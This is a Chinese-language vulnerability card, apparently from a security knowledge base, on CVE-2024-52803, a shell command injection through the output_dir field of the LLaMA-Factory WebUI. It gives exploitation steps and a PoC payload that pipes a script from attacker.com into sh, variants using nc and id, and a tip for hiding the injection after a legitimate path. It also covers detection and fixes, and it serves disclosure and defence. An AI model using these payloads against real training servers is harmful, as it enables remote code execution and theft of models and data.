---
id: ai-security-supply-chain-llamafactory-output-dir-shell-command-injection
title: LLaMA-Factory WebUI output_dir 命令注入：save_cmd 拼接 + Popen(shell=True) 在训练服务上下文执行任意命令（CVE-2024-52803，<=0.9.0）
type: scenario
domain: ai-security
path: ai-security/supply-chain
technique: llamafactory-output-dir-shell-command-injection
tags:
- ai-security
- llamafactory
- command-injection
- shell-true
- training-framework
- webui
- rce
cve:
- CVE-2024-52803
severity: high
confidence: medium
status: verified
created: '2026-12-09'
updated: '2026-12-09'
affected_versions: <=0.9.0（原文明确写“影响版本为 <=0.9.0”）
verification:
  verified_by: verifier-V1013
  verified_at: '2026-12-09T23:11:38+08:00'
  notes: 已对照原文与图07核对：runner.py 中 Popen(f llamafactory-cli train {save_cmd(args)}, shell=True)，save_cmd 返回值直接拼接、output_dir 未过滤，payload /tmp; curl http://attacker.com/exploit.sh | sh 与原文一致；CVE-2024-52803 与影响版本 <=0.9.0 原文明确，affected_versions 标注正确；原文未给完整请求/响应，卡内已注明边界。
url: /docs/ai-security/supply-chain/ai-security-supply-chain-llamafactory-output-dir-shell-command-injection/
draft: false
kb_aliases:
- CVE-2024-52803
- LLaMA-Factory 命令注入
- output_dir 命令注入
- save_cmd shell=True
- Popen shell=True 注入
- 大模型微调框架 RCE
---

## 一句话结论

LLaMA-Factory <=0.9.0 的 WebUI 训练流程中，`src/llamafactory/webui/runner.py` 把用户设置的 `output_dir` 经 `save_cmd(args)` 直接拼进命令字符串，再用 `Popen(..., shell=True)` 执行；由于没有过滤或转义，攻击者在 `output_dir` 中放入 `;`、`|` 等 shell 元字符（如 `/tmp; curl http://attacker.com/exploit.sh | sh`），即可在训练服务进程上下文中执行任意操作系统命令，形成远程命令注入/RCE。

## 原理

- **拼接路径**：WebUI 的保存/训练命令由若干参数组装成字符串，`output_dir` 作为用户可控参数原样拼接；`save_cmd(args)` 的返回值预期只是命令行片段，但它未经任何过滤就进入了最终命令串。
- **shell=True 的语义**：`subprocess.Popen(cmd, shell=True)` 会把整条命令交给 shell 解析，`;`、`|`、`&&`、`$()` 等都生效。即使拼接者本意只是“把参数拼到命令末尾”，shell 会把注入的分隔符当作新的命令边界执行。
- **为什么成立**：命令注入的根因是“数据与代码不分离”：用户数据进入了解释器（shell）的语法位置。转义缺失 + shell=True 两个条件同时满足，注入即必然；`output_dir` 本应是路径，但路径校验通常不存在或只在 UI 层。
- **影响面**：训练服务的 WebUI 往往以可访问数据集/模型目录的账号运行，命令执行可窃取模型与数据集、植入后门/恶意 checkpoint、横向到训练集群；在容器化部署中还可借挂载卷逃逸到宿主。
- **修复方向**：用参数列表 `Popen([...], shell=False)` 代替字符串；对 `output_dir` 做路径规范化与存在性/白名单校验；对命令参数做转义（如 `shlex.quote`）。
- **边界**：原文为 CVE 摘要，未给出完整请求与命令注入截图；触发入口是 WebUI 的训练/保存配置，具体参数名与版本差异需按目标确认。

## 触发条件

- 目标为 LLaMA-Factory <=0.9.0，且其 WebUI/训练服务对攻击者可达（未做网络隔离或鉴权）。
- 攻击者可控制训练参数 `output_dir`（WebUI 表单/API）。
- 服务以 `shell=True` 方式执行拼接后的保存/训练命令，且未对 `output_dir` 做字符过滤。
- 运行账号具备可被利用的权限（写工作目录、访问网络、读取模型/数据）。

## 利用步骤

1. 确认目标为 LLaMA-Factory 且版本 <=0.9.0，WebUI 可达。
2. 在训练配置中将 `output_dir` 设为带 shell 元字符的值，例如 `/tmp; curl http://attacker.com/exploit.sh | sh`（或 `| id > /tmp/pwned`、`&& nc ...`）。
3. 触发保存/训练流程，使 `save_cmd(args)` 拼出命令并由 `Popen(shell=True)` 执行；观察命令执行副作用（回连、写入文件、DNS 外带）。
4. 若需隐蔽，把注入命令放在合法路径之后并用 `;`/`&&` 分隔，保持前半段像正常输出目录，降低 UI 层校验触发概率。
5. 记录 WebUI 版本、参数路径与执行结果，作为整改/取证依据。

## PoC

```text
output_dir = /tmp; curl http://attacker.com/exploit.sh | sh
```

对应有缺陷代码路径（按原文描述）：

```text
src/llamafactory/webui/runner.py
  save_cmd(args)  →  返回含 output_dir 的命令字符串
  Popen(<拼接后的命令>, shell=True)  →  shell 解析执行注入命令
```

说明：无完整可执行 PoC（原文未给请求/响应样例）；payload 按原文示例整理，未在本机执行。

## 变体与关联

- 变体：其他训练/微调框架的 WebUI 参数（数据路径、输出目录、日志路径、模型名称）若同样进入 `shell=True` 命令，均可复用该注入方式；注入点也可换成 `\n`、`$()`、反引号。
- 关联：`[[ai-security-supply-chain-llamafactory-value-head-torch-load-pickle-rce]]`（同一框架的另一条 RCE：恶意 value head 经 torch.load pickle 执行，与本卡的命令注入为不同 sink）；`[[web-generic-sqli-inxedu-article-delete-mybatis-dollar-in]]` 等注入类卡对照“数据进入解释器语法位”的通用原理；`[[ai-security-agent-security-cai-find-file-argument-injection-rce-cve-2026-25130]]`（训练/代理工具参数注入 RCE）。
- 边界：原文为 CVE 摘要与修复代码截图，未给实际利用请求；版本敏感（<=0.9.0），新版本改用参数列表后失效；WebUI 若前置鉴权/网络隔离，攻击面收窄。

## 检测与防御

- 检测：`output_dir` 等参数中出现 `;`、`|`、`&&`、`$(`、反引号、换行；训练进程命令行中出现 shell 元字符或意外外联（curl/wget/nc）；WebUI 访问日志中异常的保存/训练请求。
- 防御：升级到修复版本；代码层用 `shell=False` + 参数列表，避免字符串拼接；对路径参数做规范化与白名单；WebUI 强制鉴权并限制来源网络；训练容器最小权限、限制出网。
- 响应：发现注入后终止训练任务、检查服务账号命令历史与网络连接、排查模型/数据是否被篡改或外带，轮换相关凭证。
